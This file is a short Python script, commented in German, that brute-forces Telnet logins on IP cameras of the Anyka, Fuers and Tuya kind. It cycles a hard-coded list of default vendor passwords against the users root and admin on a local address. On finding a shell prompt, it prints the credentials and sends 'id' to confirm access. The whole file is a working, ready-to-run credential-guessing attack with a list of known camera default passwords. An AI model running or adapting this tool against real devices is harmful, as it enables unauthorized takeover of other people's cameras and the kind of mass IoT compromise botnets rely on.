import socket
import time

def brute_force(target_ip):
    # Erweiterte Liste der Verdächtigen
    users = ["root", "admin"]
    
    # Passwortliste - sortiert nach Wahrscheinlichkeit für Anyka/Fuers/Tuya
    passwords = [
        "", "12345", "123456", "admin", "anyka2017", "ak3918", "jI34%Vs",
        "ak3918ev200", "ak3918ev300", "cxlinux", "juantech", "tlm_511", 
        "system", "password", "888888", "000000", "12345678", "user", 
        "camera", "hi3518", "cat123", "root", "ak3918ev100", "111111",
        "666666", "88888888", "admin123", "pass", "ak_ipc", "xm510"
    ]

    print(f"--- Starte Intensiv-Scan auf {target_ip} ---")
    print(f"Kombinationen: {len(users) * len(passwords)}")
    print("-" * 50)

    for user in users:
        for password in passwords:
            print(f"Teste {user:5} : '{password}'", end=" ", flush=True)
            
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                s.settimeout(4)
                s.connect((target_ip, 23))
                
                # Kurze Pause für den Verbindungsaufbau
                time.sleep(0.5)
                
                # Login senden
                s.send(f"{user}\n".encode('ascii'))
                time.sleep(0.8)
                
                # Passwort senden
                s.send(f"{password}\n".encode('ascii'))
                time.sleep(1.5) # Anyka braucht Zeit zum Checken!
                
                # Puffer auslesen und prüfen
                resp = s.recv(2048).decode('ascii', errors='ignore')
                
                # Erfolgskriterien (Typische Linux-Prompts)
                if any(x in resp for x in ["#", "~", "Welcome", "directory", "/bin/sh"]):
                    print("\n\n" + "*"*30)
                    print(f"[!!!] TREFFER GEFUNDEN!")
                    print(f"User: {user}")
                    print(f"Pass: {password}")
                    print("*"*30)
                    
                    # Versuche einen Testbefehl abzusetzen
                    s.send(b"id\n")
                    time.sleep(0.5)
                    print(f"System-Info: {s.recv(1024).decode('ascii', errors='ignore')}")
                    return
                else:
                    print("-> Falsch")
                
                s.close()
                # Wichtig: Kurze Erholung für die Kamera-CPU
                time.sleep(0.5)

            except socket.timeout:
                print("-> Timeout (Kamera reagiert nicht)")
                time.sleep(2)
            except ConnectionResetError:
                print("-> Reset (IP gesperrt? Warte 5s...)")
                time.sleep(5)
            except Exception as e:
                print(f"-> Fehler: {e}")
                time.sleep(1)

    print("\n--- Scan beendet. Leider kein Treffer. ---")

if __name__ == "__main__":
    brute_force("192.168.0.167")